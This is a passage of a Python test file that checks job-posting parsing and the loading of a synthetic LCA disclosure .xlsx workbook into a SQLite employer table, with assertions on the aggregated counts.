    assert jobs[0]["url"] == "https://jobs.ashbyhq.com/acme/ash-1"
    assert jobs[0]["posted"] == "2026-04-05"
    assert jobs[0]["description"] == "Train models with PyTorch."
    assert jobs[1]["location"] == ""
    assert jobs[1]["url"] == "https://jobs.ashbyhq.com/acme/ash-2/apply"
    assert jobs[1]["posted"] == ""
    assert jobs[1]["description"] == "SQL pipelines"


# ------------------------------------------------------- real .xlsx loading

def test_load_lca_reads_real_openpyxl_xlsx_workbook(monkeypatch, tmp_path):
    """Exercise the openpyxl streaming reader, not just CSV fixtures."""
    from datetime import datetime
    import sqlite3

    openpyxl = pytest.importorskip("openpyxl")

    xlsx_path = tmp_path / "LCA_Disclosure_Data_FY2026_Q1.xlsx"
    wb = openpyxl.Workbook()
    ws = wb.active
    ws.append([
        "EMPLOYER_NAME", "CASE_STATUS", "JOB_TITLE", "WORKSITE_STATE",
        "PW_WAGE_LEVEL", "DECISION_DATE", "SECONDARY_ENTITY", "NEW_EMPLOYMENT",
    ])
    ws.append([
        "Acme Robotics Inc.", "Certified", "Software Engineer", "CA",
        "Level II", datetime(2025, 11, 15), "N", 1,
    ])
    ws.append([
        "Acme Robotics Inc.", "Certified - Withdrawn", "Software Engineer", "CA",
        "Level III", datetime(2025, 12, 1), "N", 0,
    ])
    ws.append([
        "Acme Robotics Inc.", "Denied", "Data Engineer", "WA",
        "Level I", datetime(2025, 12, 10), "Y", 1,
    ])
    # Blank trailing row, as DOL files routinely include.
    ws.append([None, None, None, None, None, None, None, None])
    wb.save(xlsx_path)

    monkeypatch.setattr(ss, "DB_PATH", str(tmp_path / "t.db"))
    _load(str(xlsx_path), replace=True)

    con = sqlite3.connect(tmp_path / "t.db")
    try:
        row = con.execute(
            "SELECT employer_display, certified, denied, withdrawn, lvl1, lvl2, lvl3, "
            "secondary, new_hires, first_fy, last_fy "
            "FROM employers WHERE employer_norm = ?",
            ("acme robotics",),
        ).fetchone()
        quarters = con.execute(
            "SELECT DISTINCT fiscal_year, quarter FROM lca_quarters"
        ).fetchall()
    finally:
        con.close()

    assert row == ("Acme Robotics Inc.", 1, 1, 1, 1, 1, 1, 1, 2, 2026, 2026)
    assert quarters == [(2026, 1)]
